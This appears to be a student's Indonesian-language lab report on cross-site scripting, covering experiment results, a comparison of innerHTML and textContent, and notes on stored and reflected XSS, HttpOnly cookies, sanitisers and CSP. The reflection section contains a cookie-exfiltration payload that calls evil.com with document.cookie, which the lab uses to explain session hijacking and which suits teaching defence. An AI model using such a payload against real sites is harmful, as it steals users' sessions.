Eksperimen 1: 
muncul komentar yang bernama "hacker"

Eksperimen 2:
Ini bekerja walaupun tanpa tag (script) karena browser dapat mengeksekusi JavaScript melalui atribut event pada elemen HTML (misalnya pada elemen gambar saat terjadi error). Ketika aplikasi menampilkan input pengguna tanpa validasi atau escaping, browser akan memprosesnya sebagai HTML dan menjalankan event tersebut, sehingga kode JavaScript tetap bisa dieksekusi meskipun tidak menggunakan tag <script>.

Eksperimen 3:
yang muncul di alert = "cookie"
Refleksi: Jika attacker mengganti alert() dengan fetch('https://evil.com?cookie=' + document.cookie), apa yang akan terjadi?
Jika alert() diganti dengan fetch('https://evil.com?cookie=' + document.cookie), maka browser korban akan mengirim cookie ke server attacker secara diam-diam. Korban tidak melihat apa pun, tetapi attacker dapat mencuri cookie (termasuk session ID). Jika cookie tersebut adalah cookie login, attacker bisa mengambil alih sesi pengguna (session hijacking).

Eksperimen 4:
Background (latar belakang) halaman berubah jadi warna merah

 Eksperimen 5:
 di langkah pertama menampilkan hacker beserta kodenya
 tidak menampilkan gambar 
 tidak muncul alert

 Eksperimen 6: Bandingkan Kode
 perbedaan kode antara vulnerable dan secure:
 ```
// VULNERABLE
container.innerHTML = `<div>${userInput}</div>`;

// SECURE
const div = document.createElement('div');
div.textContent = userInput;
container.appendChild(div);
```
Jawabanya: Versi secure tidak rentan terhadap XSS karena input pengguna dimasukkan ke halaman menggunakan textContent, bukan innerHTML. Dengan textContent, browser akan memperlakukan input sebagai teks biasa, bukan sebagai kode HTML atau JavaScript. Akibatnya, meskipun pengguna memasukkan tag atau script berbahaya, kode tersebut tidak akan diparse atau dieksekusi oleh browser, sehingga serangan XSS dapat dicegah.

JAWABAN REFLEKSI:
- Mengapa <img onerror> bisa menjalankan JavaScript?
Karena onerror adalah event handler HTML. Saat browser gagal memuat gambar (src error), event onerror dipicu dan JavaScript di dalam atribut itu dieksekusi oleh browser.
Kalau input user tidak disanitasi, attacker bisa nyelipkan kode JS lewat atribut ini → XSS.

- Perbedaan Stored XSS vs Reflected XSS (dari perspektif attacker)
*Stored XSS
Payload disimpan di server (database, komentar, profil).
Lebih berbahaya & persistent: korban cukup buka halaman, script jalan otomatis.
*Reflected XSS
Payload ada di request (URL, form) dan langsung dipantulkan ke response.
Butuh social engineering: attacker harus memancing korban klik link.
Attacker lebih “suka” Stored XSS karena skalanya besar dan awet.

- Mengapa HttpOnly cookie penting dalam konteks XSS?
Karena cookie dengan flag HttpOnly tidak bisa diakses lewat JavaScript (document.cookie).
Jadi walaupun XSS berhasil:
Session cookie tidak bisa dicuri
Mengurangi risiko session hijacking

- Menampilkan rich text tapi tetap aman, caranya?
Pendekatan yang aman:
Whitelist tag & atribut (misalnya hanya <b>, <i>, <p>, <a href>).
Gunakan sanitizer library, contoh:
DOMPurify (frontend)
HTML Purifier (PHP)
Escape default, lalu hanya “unescape” elemen yang diizinkan.

- Kegunaan Content Security Policy (CSP) header
CSP adalah lapisan pertahanan tambahan untuk XSS dengan cara:
Membatasi sumber script yang boleh dijalankan
Memblok inline script & eval
Mencegah data dikirim ke domain asing
